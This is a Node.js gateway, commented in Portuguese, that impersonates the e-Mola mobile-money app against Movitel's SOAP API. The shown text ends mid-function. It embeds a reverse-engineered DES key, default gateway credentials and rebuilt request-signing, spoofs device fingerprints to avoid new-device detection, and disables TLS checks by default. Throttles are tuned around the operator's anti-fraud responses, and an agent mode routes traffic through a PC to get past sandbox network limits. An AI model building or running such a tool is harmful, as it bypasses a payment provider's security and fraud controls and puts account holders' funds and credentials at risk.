'use strict';
/* =========================================================================
 * e-Mola REST Gateway  (para deploy no Render.com)
 * -------------------------------------------------------------------------
 * Substitui o gateway antigo: expõe os 7 endpoints REST que o app já chama
 * e traduz cada um para o SOAP real do EmolaGw (apiemola.movitel.co.mz:8620).
 *
 * Toda a engenharia reversa validada em produção está aqui:
 *   - versao como STRING semver (APP_CONFIG.VERSION = '2.3.3') em
 *     clientVersion/versionCode/currentVersion - NUNCA o versionCode 2217
 *   - passWord/srcPass = encryptDes(PIN): DES/ECB/PKCS5, chave
 *     A1 E3 C2 19 19 AD EE AB, saida hex minusculo
 *   - secInfo = Base64(IV || AES-128-CBC(rand16 ::: versao ::: checkSum,
 *     chave derivada do accessToken)) - so em operacoes POS-login
 *   - checkSum nunca vai no envelope; e o PAYLOAD do secInfo; slots vazios
 *     ficam com o literal 'undefined' (quirk JS que o gw espera)
 *   - currentVersion+lang no checkVersion; appReqTime = epoch ms
 *   - correlationId = UUID v4; createDate do saldo = DDMMYYHHmmss000
 *   - fuso Africa/Maputo em TODOS os timestamps (Render corre em UTC!)
 *   - uma sessao e-Mola por conta: login novo derruba o anterior (USSD)
 *
 * Zero dependencias: so modulos nativos do Node >= 18.
 * ========================================================================= */

const http = require('http');
const https = require('https');
const crypto = require('crypto');

/* ----------------------------- CONFIG ---------------------------------- */
const PORT = Number(process.env.PORT || 3000);
const API_KEY = process.env.EMOLA_API_KEY || 'root4you_qcMozambique';

const EMOLA_HOST = process.env.EMOLA_HOST || 'apiemola.movitel.co.mz';
const EMOLA_PORT = process.env.EMOLA_PORT || 8620;
const EMOLA_PATH = process.env.EMOLA_PATH || '/EmolaGw';
const GW_USER = process.env.EMOLA_GW_USER || 'd1f213bea72db63c4687ccba21e07165';
const GW_PASS = process.env.EMOLA_GW_PASS || 'd1f213bea72db63cbe0d322c6bef105a';

// EMOLA_LEGACY_232=1: replica o gateway ANTIGO que fez transferencias reais
// ate 29/11 (psdes.ps1): versao 2.3.2 + nonce de 16 chars no secInfo
const LEGACY = String(process.env.EMOLA_LEGACY_232 || '') === '1';
let APP_VERSION = process.env.EMOLA_APP_VERSION || '2.3.3';
if (LEGACY) APP_VERSION = '2.3.2'; // protocolo do gateway antigo
const CLIENT_OS = 'android';
const LANG = process.env.EMOLA_LANG || 'pt';
const SALT = 'Zop0st!@#';
const ONNET_FEE = Number(process.env.EMOLA_ONNET_FEE || 0); // p2p on-net observado: 0

const SOAP_TIMEOUT_MS = Number(process.env.EMOLA_TIMEOUT_MS || 20000);
const SOAP_RETRY_WAIT_MS = 2000; // igual ao gw() do app (1 retry, 2s)
const SESSION_TTL_MS = 4 * 60 * 60 * 1000;
const FEE_CACHE_MS = 2 * 60 * 1000;
const VOUCHER_MIN_INTERVAL_MS = 10 * 1000;

/* ----------------------------- CRYPTO ---------------------------------- */
/* DES puro em JS (FIPS 46-3): o OpenSSL 3 do Node moderno desativa DES
 * (ERR_OSSL_EVP_UNSUPPORTED) - implementacao propria, validada contra os
 * vetores reais do encryptDes nativo do app (ex.: 020309 -> ef76fdfbec842752) */
const DES_KEY = Buffer.from([0xA1, 0xE3, 0xC2, 0x19, 0x19, 0xAD, 0xEE, 0xAB]);

const PC1 = [57,49,41,33,25,17,9,1,58,50,42,34,26,18,10,2,59,51,43,35,27,19,11,3,60,52,44,36,63,55,47,39,31,23,15,7,62,54,46,38,30,22,14,6,61,53,45,37,29,21,13,5,28,20,12,4];
const PC2 = [14,17,11,24,1,5,3,28,15,6,21,10,23,19,12,4,26,8,16,7,27,20,13,2,41,52,31,37,47,55,30,40,51,45,33,48,44,49,39,56,34,53,46,42,50,36,29,32];
const SHIFTS = [1,1,2,2,2,2,2,2,1,2,2,2,2,2,2,1];
const IP = [58,50,42,34,26,18,10,2,60,52,44,36,28,20,12,4,62,54,46,38,30,22,14,6,64,56,48,40,32,24,16,8,57,49,41,33,25,17,9,1,59,51,43,35,27,19,11,3,61,53,45,37,29,21,13,5,63,55,47,39,31,23,15,7];
const FP = [40,8,48,16,56,24,64,32,39,7,47,15,55,23,63,31,38,6,46,14,54,22,62,30,37,5,45,13,53,21,61,29,36,4,44,12,52,20,60,28,35,3,43,11,51,19,59,27,34,2,42,10,50,18,58,26,33,1,41,9,49,17,57,25];
const EXP = [32,1,2,3,4,5,4,5,6,7,8,9,8,9,10,11,12,13,12,13,14,15,16,17,16,17,18,19,20,21,20,21,22,23,24,25,24,25,26,27,28,29,28,29,30,31,32,1];
const PP = [16,7,20,21,29,12,28,17,1,15,23,26,5,18,31,10,2,8,24,14,32,27,3,9,19,13,30,6,22,11,4,25];
const SBOX = [
  [14,4,13,1,2,15,11,8,3,10,6,12,5,9,0,7,0,15,7,4,14,2,13,1,10,6,12,11,9,5,3,8,4,1,14,8,13,6,2,11,15,12,9,7,3,10,5,0,15,12,8,2,4,9,1,7,5,11,3,14,10,0,6,13],
  [15,1,8,14,6,11,3,4,9,7,2,13,12,0,5,10,3,13,4,7,15,2,8,14,12,0,1,10,6,9,11,5,0,14,7,11,10,4,13,1,5,8,12,6,9,3,2,15,13,8,10,1,3,15,4,2,11,6,7,12,0,5,14,9],
  [10,0,9,14,6,3,15,5,1,13,12,7,11,4,2,8,13,7,0,9,3,4,6,10,2,8,5,14,12,11,15,1,13,6,4,9,8,15,3,0,11,1,2,12,5,10,14,7,1,10,13,0,6,9,8,7,4,15,14,3,11,5,2,12],
  [7,13,14,3,0,6,9,10,1,2,8,5,11,12,4,15,13,8,11,5,6,15,0,3,4,7,2,12,1,10,14,9,10,6,9,0,12,11,7,13,15,1,3,14,5,2,8,4,3,15,0,6,10,1,13,8,9,4,5,11,12,7,2,14],
  [2,12,4,1,7,10,11,6,8,5,3,15,13,0,14,9,14,11,2,12,4,7,13,1,5,0,15,10,3,9,8,6,4,2,1,11,10,13,7,8,15,9,12,5,6,3,0,14,11,8,12,7,1,14,2,13,6,15,0,9,10,4,5,3],
  [12,1,10,15,9,2,6,8,0,13,3,4,14,7,5,11,10,15,4,2,7,12,9,5,6,1,13,14,0,11,3,8,9,14,15,5,2,8,12,3,7,0,4,10,1,13,11,6,4,3,2,12,9,5,15,10,11,14,1,7,6,0,8,13],
  [4,11,2,14,15,0,8,13,3,12,9,7,5,10,6,1,13,0,11,7,4,9,1,10,14,3,5,12,2,15,8,6,1,4,11,13,12,3,7,14,10,15,6,8,0,5,9,2,6,11,13,8,1,4,10,7,9,5,0,15,14,2,3,12],
  [13,2,8,4,6,15,11,1,10,9,3,14,5,0,12,7,1,15,13,8,10,3,7,4,12,5,6,11,0,14,9,2,7,11,4,1,9,12,14,2,0,6,10,13,15,3,5,8,2,1,14,7,4,10,8,13,15,12,9,0,3,5,6,11],
];

function bitsFromBytes(bytes) {
  const bits = new Array(bytes.length * 8);
  for (let i = 0; i < bytes.length; i++)
    for (let j = 0; j < 8; j++) bits[i * 8 + j] = (bytes[i] >> (7 - j)) & 1;
  return bits;
}
function permute(bits, table) { return table.map((p) => bits[p - 1]); }
function rol(arr, n) { return arr.slice(n).concat(arr.slice(0, n)); }
function desSubkeys(keyBytes) {
  const k = permute(bitsFromBytes(keyBytes), PC1);
  let C = k.slice(0, 28), D = k.slice(28);
  const out = [];
  for (let r = 0; r < 16; r++) {
    C = rol(C, SHIFTS[r]); D = rol(D, SHIFTS[r]);
    out.push(permute(C.concat(D), PC2));
  }
  return out;
}
function feistel(R, K) {
  const x = permute(R, EXP).map((b, i) => b ^ K[i]);
  let out = [];
  for (let i = 0; i < 8; i++) {
    const b = x.slice(i * 6, i * 6 + 6);
    const row = (b[0] << 1) | b[5];
    const col = (b[1] << 3) | (b[2] << 2) | (b[3] << 1) | b[4];
    const v = SBOX[i][row * 16 + col];
    out.push((v >> 3) & 1, (v >> 2) & 1, (v >> 1) & 1, v & 1);
  }
  return permute(out, PP);
}
function desBlock(block, ks) {
  const ip = permute(bitsFromBytes(block), IP);
  let L = ip.slice(0, 32), R = ip.slice(32);
  for (let r = 0; r < 16; r++) {
    const f = feistel(R, ks[r]);
    const newR = L.map((b, i) => b ^ f[i]);
    L = R; R = newR;
  }
  const fp = permute(R.concat(L), FP);
  const out = Buffer.alloc(8);
  for (let i = 0; i < 64; i++) if (fp[i]) out[i >> 3] |= 1 << (7 - (i & 7));
  return out;
}
function desEncryptHex(s) {
  const padLen = 8 - (s.length % 8);
  const buf = Buffer.concat([Buffer.from(String(s), 'utf8'), Buffer.alloc(padLen, padLen)]);
  const ks = desSubkeys(DES_KEY);
  const out = [];
  for (let i = 0; i < buf.length; i += 8) out.push(desBlock(buf.slice(i, i + 8), ks));
  return Buffer.concat(out).toString('hex');
}

const B64_RE = /^(?:[A-Za-z0-9+/]{4})*(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?$/;

// replica Tf/a.java (AesCrypto): q(secretKey)
function aesKeyFromToken(token) {
  const t = String(token || '');
  if (B64_RE.test(t)) {
    try {
      const raw = Buffer.from(t, 'base64');
      const k = Buffer.alloc(16);
      raw.copy(k, 0, 0, Math.min(raw.length, 16)); // copyOf(...,16) = zero-pad/trunca
      return k;
    } catch (e) { /* cai para o ramo de repeticao */ }
  }
  let s = t;
  while (s.length < 16) s += t;
  return Buffer.from(s.slice(0, 16), 'utf8');
}

const ALNUM = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
function randAlnum(n) {
  let out = '';
  for (let i = 0; i < n; i++) out += ALNUM[crypto.randomInt(ALNUM.length)];
  return out;
}

// replica getStandardParams -> encryptPayload(version, checkSum, sessionToken)
function makeSecInfo(payload, token) {
  // p() do modulo nativo AesCrypto (Tf/a.java): 10 chars aleatorios de
  // [A-Za-z0-9] - plaintext = <nonce10>:::<versao>:::<checkSum>
  const plain = randAlnum(LEGACY ? 16 : 10) + ':::' + APP_VERSION + ':::' + payload;
  const iv = crypto.randomBytes(16);
  const c = crypto.createCipheriv('aes-128-cbc', aesKeyFromToken(token), iv);
  const ct = Buffer.concat([c.update(plain, 'utf8'), c.final()]);
  return Buffer.concat([iv, ct]).toString('base64');
}

/* ------------------------- TIMESTAMPS (Maputo) -------------------------- */
const TZ = 'Africa/Maputo';
const p2 = (n) => String(n).padStart(2, '0');
function maputoParts(d = new Date()) {
  const f = new Intl.DateTimeFormat('en-GB', {
    timeZone: TZ, year: 'numeric', month: '2-digit', day: '2-digit',
    hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false,
  }).formatToParts(d).reduce((a, x) => { a[x.type] = x.value; return a; }, {});
  if (f.hour === '24') f.hour = '00';
  return f;
}
// 20261201002510 (YYYYMMDDHHmmss)
function fmtFull(d = new Date()) { const f = maputoParts(d); return `${f.year}${f.month}${f.day}${f.hour}${f.minute}${f.second}`; }
// 30/11/2026 12:33:14.000 -> 'YYYY/MM/DD HH:mm:ss.000'
function fmtReqDate(d = new Date()) { const f = maputoParts(d); return `${f.year}/${f.month}/${f.day} ${f.hour}:${f.minute}:${f.second}.000`; }
// 301130143055000 (DDMMYYHHmmss000) - checkSum e createDate do saldo
function fmtCheckSumTs(d = new Date()) {
  const f = maputoParts(d);
  return `${f.day}${f.month}${f.year.slice(2)}${f.hour}${f.minute}${f.second}000`;
}
function epochMs(d = new Date()) { return String(d.getTime()); }

/* ------------------------- SOAP: ENVELOPE ------------------------------- */
function xmlEsc(s) {
  return String(s)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;').replace(/'/g, '&apos;');
}
function param(name, value) { return `<param name="${xmlEsc(name)}" value="${xmlEsc(value)}"/>`; }

// formato exato do app: decl + \n + XML compacto numa linha, soap:/web:, rawData '?'
function buildEnvelope(wscode, params) {
  const body = params.map(([n, v]) => param(n, v)).join('');
  const xml = '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"' +
    ' xmlns:web="http://webservice.bccsgw.viettel.com/"><soap:Body><web:gwOperation><Input>' +
    `<username>${xmlEsc(GW_USER)}</username><password>${xmlEsc(GW_PASS)}</password>` +
    `<wscode>${xmlEsc(wscode)}</wscode><rawData>?</rawData>${body}` +
    '</Input></web:gwOperation></soap:Body></soap:Envelope>';
  return '<?xml version="1.0" encoding="UTF-8"?>\n' + xml;
}

/* ---------------------- SOAP: TRANSPORTE + PARSE ------------------------ */
// keep-alive: o app real (OkHttp) REUTILIZA a ligacao TCP entre login e as
// chamadas seguintes; cada https.request novo sem agent abre ligacao fria
// app 3.3.3 manda 'Connection: close' (sem reuso TCP) e Accept: text/xml
const httpsAgent = new https.Agent({
  keepAlive: false,
  ...(process.env.EMOLA_TLS_STRICT === '1' ? {} : { rejectUnauthorized: false }),
});
// HttpClient do app 3.3.3: User-Agent = 'eMola/' + APP_CONFIG.VERSION
const EMOLA_UA = process.env.EMOLA_UA || ('eMola/' + APP_VERSION);
/* ---------------- MODO AGENTE (b52): SOAP sai do PC do dono --------------
 * A sandbox nao alcanca a Movitel (rede restrita). Com EMOLA_TRANSPORT=agent,
 * soapPost nao envia: mete o job numa fila e ESPERA o agent_pc do PC do usuario
 * buscar (GET /agent/next), enviar do IP dele e devolver (POST /agent/result).
 * Toda a logica do gateway (secInfo b50/b51, sessoes, fee/voucher/transfer)
 * corre AQUI - so o HOP de rede muda de lado.
 -------------------------------------------------------------------------- */
const AGENT_MODE = process.env.EMOLA_TRANSPORT === 'agent';
const agentQueue = [];
const agentPending = new Map(); // id -> {resolve, timer}
function agentRelay(xml, extraHeaders, timeoutMs) {
  const id = crypto.randomUUID();
  return new Promise((resolve) => {
    const timer = setTimeout(() => {
      agentPending.delete(id);
      resolve({ status: 0, body: '<gwagent><error>agent timeout</error></gwagent>' });
    }, timeoutMs + 20000);
    agentPending.set(id, { resolve: (r) => { clearTimeout(timer); resolve(r); } });
    agentQueue.push({ id, xml, headers: extraHeaders || {}, timeoutMs, at: new Date().toISOString() });
    console.log(`[AGENT] job ${id.slice(0, 8)} na fila (${agentQueue.length} em espera, ${agentPending.size} pendentes)`);
  });
}
function soapPost(xml, extraHeaders = {}, opts = {}) {
  if (AGENT_MODE) return agentRelay(xml, extraHeaders, opts.timeoutMs || SOAP_TIMEOUT_MS);
  const timeoutMs = opts.timeoutMs || SOAP_TIMEOUT_MS;
  return new Promise((resolve, reject) => {
    const data = Buffer.from(xml, 'utf8');
    const req = https.request({
      host: EMOLA_HOST, port: EMOLA_PORT, path: EMOLA_PATH, method: 'POST',
      timeout: timeoutMs, agent: httpsAgent,
      headers: {
        'Content-Type': 'text/xml; charset=utf-8', 'Content-Length': data.length,
        'Accept': 'text/xml', 'Connection': 'close',
        'User-Agent': EMOLA_UA, ...extraHeaders,
      },
      ...(process.env.EMOLA_TLS_STRICT === '1' ? {} : { rejectUnauthorized: false }),
    }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode, body: Buffer.concat(chunks).toString('utf8'), setCookie: res.headers['set-cookie'] || [] }));
    });
    req.on('timeout', () => req.destroy(new Error('timeout')));
    req.on('error', reject);
    req.end(data);
  });
}

function tag(t, xml) {
  const m = xml.match(new RegExp(`<${t}>([\\s\\S]*?)</${t}>`));
  return m ? m[1] : '';
}
function parseEmolaResponse(xml) {
  const ret = tag('return', xml) || tag('original', xml);
  let retJson = null;
  try { retJson = JSON.parse(ret); } catch (e) { /* return vazio ou texto */ }
  return {
    error: tag('error', xml),
    description: tag('description', xml),
    ret: retJson,
    gwtransid: tag('gwtransid', xml),
    raw: xml,
  };
}

// 1 retry em transitórios (502/504/timeout) com 2s - igual ao gw() do app
const DEBUG_XML = String(process.env.EMOLA_DEBUG_XML || '') === '1';
async function callEmola(wscode, params, s) {
  const allParams = params; // a ordem EXACTA do app e responsabilidade dos builders
  const xml = buildEnvelope(wscode, allParams);
  if (DEBUG_XML && s && s.token) console.log(`[XML] ${wscode}\n${xml}`); // comparar byte-a-byte com o app real (mitmproxy)
  // cookie jar por sessao: o OkHttp do app ecoa os Set-Cookie do servidor em
  // TODA chamada seguinte (sessao HTTP != token SOAP). Sem isto o servidor
  // pode olhar para a chamada como "outra ligacao" -> CM030 sessao expirada
  const cookie = s && s.cookies && Object.keys(s.cookies).length
    ? Object.entries(s.cookies).map(([k, v]) => `${k}=${v}`).join('; ') : '';
  const extraHeaders = cookie ? { Cookie: cookie } : {};
  const t0 = Date.now();
  for (let attempt = 1; attempt <= 2; attempt++) {
    try {
      const r = await soapPost(xml, extraHeaders);
      if (s && r.setCookie && r.setCookie.length) {
        for (const sc of r.setCookie) {
          const pair = String(sc).split(';')[0];
          const eq = pair.indexOf('=');
          if (eq > 0) {
            s.cookies[pair.slice(0, eq).trim()] = pair.slice(eq + 1).trim();
            console.log(`[GW] cookie <- ${pair.slice(0, eq).trim()} (${wscode})`);
          }
        }
      }
      if (DEBUG_XML) console.log(`[XML-RESP] ${wscode} HTTP ${r.status} set-cookie=${JSON.stringify(r.setCookie)}\n${String(r.body).slice(0, 1500)}`);
      console.log(`[GW] POST ${wscode} -> HTTP ${r.status} ${Date.now() - t0}ms (tentativa ${attempt})`);
      if (r.status === 502 || r.status === 504) throw new Error('HTTP ' + r.status);
      if (r.status !== 200) return { transport: true, status: r.status, message: 'HTTP ' + r.status };
      const parsed = parseEmolaResponse(r.body);
      parsed.bodyHead = String(r.body || '').replace(/\s+/g, ' ').slice(0, 1200); // b59.2: debug do formato (o saldo nao vem no ResponseMessage)
      if (parsed.error == null && parsed.ret == null && !parsed.description) {
        parsed.rawHead = String(r.body || '').slice(0, 1500);
        console.log(`[RAW] ${wscode} resposta SEM error/ret/desc (novo formato?) head=${parsed.rawHead.slice(0, 400).replace(/\s+/g, ' ')}`);
      }
      console.log(`[GW] ${wscode} error=${parsed.error || '?'} gwtransid=${parsed.gwtransid || '-'}${parsed.error !== '01' ? ' desc=' + String(parsed.description || '').slice(0, 160) : ''}`);
      if (parsed.error === '6003') {
        const pp = allParams.find((x) => x[0] === 'phone');
        if (pp) {
          fraudUntil.set(pp[1], Date.now() + FRAUD_COOLDOWN_MS);
          console.log(`[GW] 6003 anti-fraude -> ${pp[1]} em cooldown ${FRAUD_COOLDOWN_MS / 1000}s (SOAP fica cortado ate la)`);
        }
      }
      return parsed;
    } catch (e) {
      console.log(`[GW] POST ${wscode} falhou (tentativa ${attempt}): ${e.message}`);
      if (attempt === 2) return { transport: true, message: e.message };
      await new Promise((ok) => setTimeout(ok, SOAP_RETRY_WAIT_MS));
    }
  }
}

/* ---------------- DEVICE FINGERPRINT (replica getDeviceParams do app) --- */
// o app real (includeDeviceFingerprintGlobally=true) envia estes campos em
// TODA operacao SOAP; sem eles o gw da Movitel pode tratar o pedido como
// dispositivo novo ("estas a usar um dispositivo diferente"). O app do
// cliente pode sobrepor com body.device {brand, manufacturer, model, ...}
const OTP_MIN_INTERVAL_MS = Math.max(0, Number(process.env.EMOLA_OTP_MIN_INTERVAL_S != null ? process.env.EMOLA_OTP_MIN_INTERVAL_S : '15')) * 1000;
// b75 (ordem do dono 05/12): limite de OTPs = 6 pedidos, depois 60s de
// espera (substitui o tecto horario antigo de 15)
const OTP_BURST_MAX = Math.max(1, Number(process.env.EMOLA_OTP_BURST_MAX != null ? process.env.EMOLA_OTP_BURST_MAX : '6'));
const OTP_BURST_COOLDOWN_MS = Math.max(0, Number(process.env.EMOLA_OTP_BURST_COOLDOWN_S != null ? process.env.EMOLA_OTP_BURST_COOLDOWN_S : '60')) * 1000;
const FRAUD_COOLDOWN_MS = Math.max(0, Number(process.env.EMOLA_6003_COOLDOWN_S != null ? process.env.EMOLA_6003_COOLDOWN_S : '900')) * 1000;
const CUT_AFTER_TRANSFER = String(process.env.EMOLA_CUT_AFTER_TRANSFER != null ? process.env.EMOLA_CUT_AFTER_TRANSFER : '1') !== '0';
const AUTO_TRANSFER = false; // b65: EXTINTO por regra do usuario - o gateway NUNCA executa transfer sozinho ("nao pode sacar do telefone sozinho"); a transferencia so sai com o codigo SMS do humano
// b69+b79: GUARDA ANTI-CORRIDA-DE-SMS. O SMS do voucher demora ~10-20s a
// chegar; o SMS do LOGIN (tambem 6 digitos, mesma cara) ja esta no telefone.
// Provas 04/12: executes com o codigo ERRADO (do login) falharam CM030 -
// a causa real era o codigo, nao o tempo (descoberta b72). b79 (dono 05/12:
// cliente colou o codigo correcto aos 9s e levou TOO_FAST): piso baixado
// 13s -> 5s - a 9s o SMS do voucher JA PODE estar na mao e passa; <5s so o
// codigo do login pode estar visivel e a guard faz sentido. Execute antes
// do piso -> 400 TOO_FAST SEM tocar na Movitel (voucher SOBREVIVE; o cliente
// re-submete o MESMO codigo quando o SMS chegar).
const MIN_EXEC_AFTER_VOUCHER_MS = Math.max(0, Number(process.env.EMOLA_MIN_EXEC_AFTER_VOUCHER_S != null ? process.env.EMOLA_MIN_EXEC_AFTER_VOUCHER_S : 5)) * 1000;
const DEVICE_GATE_RETRIES = parseInt(process.env.EMOLA_DEVICE_GATE_RETRIES || '0', 10); // b41: 0 = devolver device_verify logo (o usuario submete o codigo SMS)

function defaultDevice() {
  return {
    brand: process.env.EMOLA_DEVICE_BRAND || 'Tecno',
    manufacturer: process.env.EMOLA_DEVICE_MANUFACTURER || 'TECNO MOBILE LIMITED',
    model: process.env.EMOLA_DEVICE_MODEL || 'TECNO Spark 10 Pro',
    type: process.env.EMOLA_DEVICE_TYPE || 'Handset',
    os_version: process.env.EMOLA_DEVICE_OS_VERSION || '34',
    memory: process.env.EMOLA_DEVICE_MEMORY || '3892310016',
    api_level: process.env.EMOLA_DEVICE_API_LEVEL || '34',
    year_class: process.env.EMOLA_DEVICE_YEAR_CLASS || '2023',
    cpu_arch: process.env.EMOLA_DEVICE_CPU_ARCH || 'arm64-v8a',
  };
}
function mergeDevice(ov) {
  const d = defaultDevice();
  if (!ov || typeof ov !== 'object') return d;
  // se o cliente manda ALGUM campo, os que faltam ficam genericos -
  // nunca misturar hardware do cliente com o perfil TECNO default
  const partial = !!(ov.brand || ov.manufacturer || ov.model || ov.device_manufacturer || ov.device_model);
  return {
    brand: ov.brand || (partial ? 'Android' : d.brand),
    manufacturer: ov.manufacturer || ov.device_manufacturer || (partial ? (ov.brand || 'Generic') : d.manufacturer),
    model: ov.model || ov.device_model || (partial ? 'Android Device' : d.model),
    type: ov.type || ov.device_type || 'Handset',
    os_version: String(ov.os_version || ov.osVersion || (partial ? '' : d.os_version)),
    memory: ov.memory != null ? String(ov.memory) : (partial ? '' : d.memory),
    api_level: ov.api_level != null ? String(ov.api_level) : (partial ? '' : d.api_level),
    year_class: ov.year_class != null ? String(ov.year_class) : (partial ? '' : d.year_class),
    cpu_arch: ov.cpu_arch || ov.cpuArchitecture || (partial ? '' : d.cpu_arch),
  };
}
function deviceParams(s) {
  const d = s && s.device ? mergeDevice(s.device) : defaultDevice();
  const out = [
    ['deviceBrand', d.brand || 'unknown'],
    ['deviceManufacturer', d.manufacturer || 'unknown'],
    ['deviceModel', d.model || 'unknown'],
    ['deviceType', d.type || 'Handset'],
    ['deviceOsVersion', String(d.os_version || '')],
    ['deviceMemory', String(d.memory || '')],
  ];
  if (d.api_level) out.push(['deviceApiLevel', String(d.api_level)]);
  if (d.year_class) out.push(['deviceYearClass', String(d.year_class)]);
  if (d.cpu_arch) out.push(['deviceCpuArch', String(d.cpu_arch)]);
  return out;
}

/* b64/b74 DISJUNTOR REMOVIDO (ordem do dono 05/12): travava vendas com cliente a fazer tudo certo. A proteccao de SMS vive agora no limite 6 OTPs -> 60s (b75), no voucher throttle e no fraudGate 6003. */

/* ---------------- ANTI-LOOP / ANTI-6003 (throttle + cooldown) ------------ */
const otpLastAt = new Map();   // phone -> ts do ultimo OTP pedido
const otpChallengeAt = new Map(); // b68: phone -> ts do ultimo getOTPLogin 01 (desafio de login)
const otpBurst = new Map();    // b75: phone -> {count, blockedUntil} - regra 6 OTPs -> 60s
const fraudUntil = new Map();  // phone -> ts ate ao qual o SOAP fica cortado
function otpGate(phone) {
  const now = Date.now();
  const last = otpLastAt.get(phone) || 0;
  if (now - last < OTP_MIN_INTERVAL_MS) return Math.ceil((OTP_MIN_INTERVAL_MS - (now - last)) / 1000);
  const b = otpBurst.get(phone);
  if (b && b.blockedUntil > now) return Math.ceil((b.blockedUntil - now) / 1000);
  return 0;
}
function otpMark(phone) {
  const now = Date.now();
  otpLastAt.set(phone, now);
  const b = otpBurst.get(phone) || { count: 0, blockedUntil: 0 };
  b.count += 1;
  if (b.count >= OTP_BURST_MAX) {
    b.blockedUntil = now + OTP_BURST_COOLDOWN_MS;
    b.count = 0;
    console.log(`[OTP-LIMIT] ${phone}: ${OTP_BURST_MAX} OTPs pedidos - cooldown ${OTP_BURST_COOLDOWN_MS / 1000}s (b75)`);
  }
  otpBurst.set(phone, b);
}
function fraudGate(phone) {
  const until = fraudUntil.get(phone) || 0;
  return until > Date.now() ? Math.ceil((until - Date.now()) / 1000) : 0;
}

/* --------------------- STANDARDS, CHECKSUM, SECINFO --------------------- */
function standards(s) {
  // b55 CORRECÇÃO BYTE-PROVADA (interceptor @14599000): o app empurra
  // standardTime SEMPRE que timeOffset esta definido - INCLUINDO 0.
  // O login de 03/12 devolveu standardTime:0 explicito -> o app real envia
  // 'standardTime=0' em TODAS as ops pos-login; nos omitiamos o campo
  // (if off !== 0) -> TODAS as ops assinadas diferiam do app nesse campo.
  // Envio standardTime sempre que o login o devolveu explicito (stKnown),
  // e tambem quando off!=0; para A/B, EMOLA_ST_MODE=never restaura o antigo.
  const off = Number(s && s.standardTime) || 0;
  const known = !!(s && s.stKnown) || off !== 0;
  const mode = String(process.env.EMOLA_ST_MODE || 'auto');
  const out = [
    ['appReqTime', String(Date.now() + off)],
    ['clientOs', CLIENT_OS],
    ['clientVersion', APP_VERSION],
    ['deviceId', s.deviceId],
  ];
  if (mode === 'always' || (mode === 'auto' && known)) out.push(['standardTime', String(off)]);
  return out;
}

// buildTransactionMessage: '"nome": valor', separador ',', Number cru, resto entre aspas
function tmItem(name, value) {
  const isNum = typeof value === 'number';
  return `"${name}": ${isNum ? value : JSON.stringify(String(value))}`;
}
function buildTm(items) { return '{' + items.map(([n, v]) => tmItem(n, v)).join(',') + '}'; }

function checkSumBalance({ corr, ts, phone, pinPlain }) {
  // b57 FIX FINAL - captura frida REAL 03/12 23:16 (emulador, app 2.3.3 vivo):
  // Password = PIN EM CLARO (020308), NAO md5 - tanto em [3] como no tm.Password!
  const tm = buildTm([
    ['Channel', 'App'], ['CreatedDate', ts], ['ServiceCode', 'CHECKBALANCE'],
    ['Password', pinPlain], ['Username', phone],
  ]);
  // [corr, tsFmt, sender, password, 'App', txMsg, sender, transferType, otp, SALT]
  return [corr, ts, phone, pinPlain, 'App', tm, phone, 'CHECKBALANCE', '', SALT].join('');
}

function checkSumTransfer({ corr, ts, phone, dest, amount, fee, total, label = 'Transfer_ACC', password = '', otp = '' }) {
  const tm = buildTm([
    ['currencyId', 3], ['account', dest], ['amount', amount], ['fee', fee],
    ['total', total], ['note', ''], ['feeId', '0'], ['transferType', 2],
  ]);
  // b50 FIX DECISIVO - bundle 2.3.3 @41000407 byte-provado:
  // [corr, tsFmt, sender, password, 'App', txMsg, sender, transferType, otp, SALT]
  // posicao [6] = SENDER repetido (bundle antigo/2.2 usava ts aqui; o server
  // passou a exigir a nova a 30/11 18:20 -> CM030 em toda op assinada)
  // - fase fee: password/otp ausentes no caller do app -> join('') -> VAZIO
  // - execute: password = encPIN, otp = codigo real digitado
  return [corr, ts, phone, password, 'App', tm, phone, label, otp, SALT].join('');
}
// rotulo do checkSum por tipo de destino (bundle: TRANSFER_OFFNET_ACC)
function transferLabel(dest) {
  return /^8[6-8]\d{7}$/.test(dest) ? 'Transfer_ACC' : 'SimoTransferToMpesa';
}
// operacao SOAP por tipo de destino: on-net 86/87/88 -> TranferAcc;
// off-net 82/83 (Tmcel) e 84/85 (Vodacom/mPesa) -> TranferSIMO
function transferOp(dest) {
  return /^8[6-8]\d{7}$/.test(dest) ? 'emola_TranferAcc' : 'emola_TranferSIMO';
}

// b43 A/B do secInfo: o historico (payload '[object Object],...') FUNCIONA;
// saldo/fee (payload checkSum) dao CM030. wantRawSec() manda o payload raw
// nas ops de dinheiro -> se passarem, o servidor VALIDA o conteudo do secInfo
// (e o nosso checkSum nao bate certo na comparacao); se continuarem CM030,
// o servidor exige SOTP-vinculo nas ops de dinheiro. body.secinfo_raw:1 ou env
// EMOLA_SECINFO_PLAIN=1 liga o raw globalmente.
const SECINFO_PLAIN_DEFAULT = String(process.env.EMOLA_SECINFO_PLAIN || '0') === '1';
function rawObjPayload(s, params) {
  return params.concat(deviceParams(s)).map(() => '[object Object]').join(',');
}
function wantRawSec(v) { return SECINFO_PLAIN_DEFAULT || v === 1 || v === true || String(v) === '1'; }

function withSecInfo(s, params, payload) {
  // ordem EXACTA do bundle 3.3.3 (createSOAPEnvelope): [opParams(sem checkSum), deviceParams, appReqTime, clientOs, clientVersion, deviceId, standardTime, secInfo, clientInfo]
  const all = params.concat(deviceParams(s)).concat(standards(s));
  if (s.token) {
    all.push(['secInfo', makeSecInfo(payload, s.token)]);
    // b55.2: conteudo do clientInfo e A/B testavel (hipotese: userId vs phone)
    const ci = String(process.env.EMOLA_CLIENT_INFO || 'phone');
    let v = s.phone;
    if (ci === 'userId') v = s.userId || s.phone;
    else if (ci === 'userName') v = s.userName || s.phone;
    if (ci !== 'none') all.push(['clientInfo', v]);
  }
  return all;
}

/* ----------------------------- SESSOES --------------------------------- */
const sessions = new Map(); // session_id -> sessao
const byPhone = new Map();  // phone -> session_id (1 sessao ativa por numero)

function loadDeviceIds() {
  // equivalente do secure storage do app: ficheiro JSON ao lado do server
